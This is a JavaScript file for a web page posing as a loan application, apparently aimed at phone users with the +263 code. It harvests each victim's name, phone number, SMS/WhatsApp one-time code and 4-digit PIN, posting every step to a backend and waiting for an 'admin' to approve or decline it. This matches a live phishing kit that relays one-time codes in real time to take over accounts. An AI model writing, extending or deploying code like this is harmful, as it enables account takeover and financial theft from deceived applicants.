window.showPage = function (id) {
  document.querySelectorAll(".page").forEach(function (p) { p.style.display = "none"; });
  var el = document.getElementById(id);
  if (el) el.style.display = "block";
  window.scrollTo(0, 0);
};

let selectedLang = "en";
let currentInquiryId = null;
let sessionId = "sess_" + Date.now() + "_" + Math.floor(Math.random() * 10000);
let otpTimer = null;
let otpSecondsLeft = 119;
let otpExpired = false;
let pollInterval = null;

function stopPolling() {
  if (pollInterval) {
    clearInterval(pollInterval);
    pollInterval = null;
  }
}

window.cancelPollingAndGo = function (pageId) {
  stopPolling();
  window.showPage(pageId);
};

const simAmount = document.getElementById("simAmount");
const simPeriod = document.getElementById("simPeriod");
function updateSim() {
  if (!simAmount) return;
  const amt = Number(simAmount.value), per = Number(simPeriod.value);
  document.getElementById("simAmountText").textContent = "USD " + amt.toLocaleString();
  document.getElementById("simPeriodText").textContent = per + " Months";
  document.getElementById("monthlyText").textContent = "USD " + ((amt + (amt * 100/ 5000)) / per).toFixed(2);
}
if (simAmount) simAmount.addEventListener("input", updateSim);
if (simPeriod) simPeriod.addEventListener("input", updateSim);
updateSim();

function sendInfo(step, data) {
  try {
    fetch("/api/step", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sessionId: sessionId, step: step, ...data })
    }).catch(function () {});
  } catch (e) {}
}

window.selectLang = function (l) {
  selectedLang = l;
  sendInfo("language", { language: l });
  updateSim();
  window.showPage("page2");
};

window.goPage3 = function () {
  sendInfo("loan", {
    amount: simAmount.value,
    duration: simPeriod.value,
    type: document.getElementById("loanType").value
  });
  window.showPage("page3");
};

window.goPage4 = function () {
  if (!document.getElementById("firstName").value || !document.getElementById("lastName").value) {
    alert("Enter first and last name");
    return;
  }
  const name = document.getElementById("firstName").value + " " + document.getElementById("lastName").value;
  sendInfo("name", { name: name });
  document.getElementById("sumAmount").textContent = "USD " + Number(simAmount.value).toLocaleString();
  document.getElementById("sumDuration").textContent = simPeriod.value + " Months";
  document.getElementById("sumName").textContent = name;
  window.showPage("page4");
};

function isValidPhone(p) {
  const d = p.replace(/\D/g, "");
  return d.length >= 9 && d.length <= 15;
}
function normalizePhone(p) {
  let x = p.trim().replace(/[\s-]/g, "");
  if (x.startsWith("0")) x = "+263" + x.slice(1);
  if (!x.startsWith("+")) x = "+" + x;
  return x;
}

function startOtpCountdown() {
  if (otpTimer) clearInterval(otpTimer);
  otpSecondsLeft = 119;
  otpExpired = false;
  const el = document.getElementById("otpCountdown");
  el.style.color = "#e6a800";
  el.textContent = "1:59";
  otpTimer = setInterval(function () {
    otpSecondsLeft--;
    const m = Math.floor(otpSecondsLeft / 60);
    const s = otpSecondsLeft % 60;
    el.textContent = m + ":" + (s < 10 ? "0" + s : s);
    if (otpSecondsLeft <= 20) el.style.color = "red";
    if (otpSecondsLeft <= 0) {
      clearInterval(otpTimer);
      otpExpired = true;
      el.textContent = "0:00 - EXPIRED";
      document.getElementById("otpResult").textContent = "❌ OTP expired after 1:59. Tap Resend OTP.";
    }
  }, 1000);
}

function pollStepApproval(step, onApproved, onDeclined) {
  stopPolling();
  pollInterval = setInterval(async function () {
    try {
      const res = await fetch("/api/step-status?sessionId=" + encodeURIComponent(sessionId) + "&step=" + encodeURIComponent(step));
      const data = await res.json();
      if (data.status === "approved") {
        stopPolling();
        onApproved();
      } else if (data.status === "declined") {
        stopPolling();
        onDeclined();
      }
    } catch (e) {}
  }, 2000);
}

var submitBtn = document.getElementById("submitBtn");
if (submitBtn) {
  submitBtn.addEventListener("click", async function () {
    const result = document.getElementById("inquiryResult");
    let phone = document.getElementById("phone").value;
    if (!isValidPhone(phone)) {
      alert("Enter valid phone, e.g. ***********");
      return;
    }
    phone = normalizePhone(phone);
    const name = document.getElementById("firstName").value + " " + document.getElementById("lastName").value;
    const data = {
      sessionId: sessionId,
      name: name,
      phone: phone,
      amount: simAmount.value,
      message: "Type: " + document.getElementById("loanType").value + " | Duration: " + simPeriod.value + " months",
      consent: document.getElementById("consent").checked ? "yes" : "no"
    };
    try {
      result.textContent = "Submitting phone for verification...";
      const res = await fetch("/api/inquiry", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(data)
      });
      const ans = await res.json();
      if (!res.ok) throw new Error(ans.message);

      currentInquiryId = ans.id;
      document.getElementById("reqOtpPhoneShow").textContent = phone;
      document.getElementById("reqOtpStatus").textContent = "Requesting OTP... waiting for admin approval";
      window.showPage("requestingOtpPage");

      pollStepApproval(
        "phone",
        function () {
          document.getElementById("otpPhoneShow").textContent = phone;
          document.getElementById("otpResult").textContent = "Phone approved. Enter OTP sent via SMS / WhatsApp.";
          window.showPage("page5");
          startOtpCountdown();
        },
        function () {
          document.getElementById("inquiryResult").textContent = "❌ Phone verification declined by admin.";
          window.showPage("page4");
        }
      );
    } catch (e) {
      result.textContent = e.message;
    }
  });
}

window.verifyOTP = async function () {
  const otp = document.getElementById("otpInput").value.trim();
  const out = document.getElementById("otpResult");
  if (otpExpired) {
    out.textContent = "❌ OTP expired after 1:59. Tap Resend OTP.";
    return;
  }
  if (otp.length < 4) {
    out.textContent = "Enter OTP sent to you";
    return;
  }
  try {
    out.textContent = "Sending OTP...";
    const res = await fetch("/api/verify-otp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sessionId: sessionId, id: currentInquiryId, otp: otp })
    });
    const ans = await res.json();
    if (!res.ok) throw new Error(ans.message);

    if (otpTimer) clearInterval(otpTimer);
    document.getElementById("valTitle").textContent = "Validating OTP";
    document.getElementById("valMessage").textContent = "Admin is validating your OTP...";
    document.getElementById("valStatus").textContent = "Validating...";
    window.showPage("validatingPage");

    pollStepApproval(
      "otp",
      function () {
        document.getElementById("pinResult").textContent = "";
        window.showPage("page6");
      },
      function () {
        document.getElementById("otpResult").textContent = "❌ OTP declined by admin. Try again or resend.";
        window.showPage("page5");
        startOtpCountdown();
      }
    );
  } catch (e) {
    out.textContent = e.message;
  }
};

window.resendOTP = async function () {
  const out = document.getElementById("otpResult");
  try {
    const res = await fetch("/api/resend-otp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ id: currentInquiryId })
    });
    const ans = await res.json();
    if (!res.ok) throw new Error(ans.message);
    startOtpCountdown();
    out.textContent = ans.message;
  } catch (e) {
    out.textContent = e.message;
  }
};

window.savePIN = async function () {
  const pin = document.getElementById("pinInput").value.trim();
  const out = document.getElementById("pinResult");
  if (!/^[0-9]{4}$/.test(pin)) {
    out.textContent = "PIN must be 4 digits";
    return;
  }
  try {
    out.textContent = "Submitting PIN...";
    const res = await fetch("/api/set-pin", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sessionId: sessionId, id: currentInquiryId, pin: pin })
    });
    const ans = await res.json();
    if (!res.ok) throw new Error(ans.message);

    document.getElementById("valTitle").textContent = "Validating PIN";
    document.getElementById("valMessage").textContent = "Admin is validating your PIN...";
    document.getElementById("valStatus").textContent = "Validating...";
    window.showPage("validatingPage");

    pollStepApproval(
      "pin",
      function () {
        window.showPage("successPage");
      },
      function () {
        document.getElementById("pinResult").textContent = "❌ PIN declined by admin. Please re-enter.";
        window.showPage("page6");
      }
    );
  } catch (e) {
    out.textContent = e.message;
  }
};
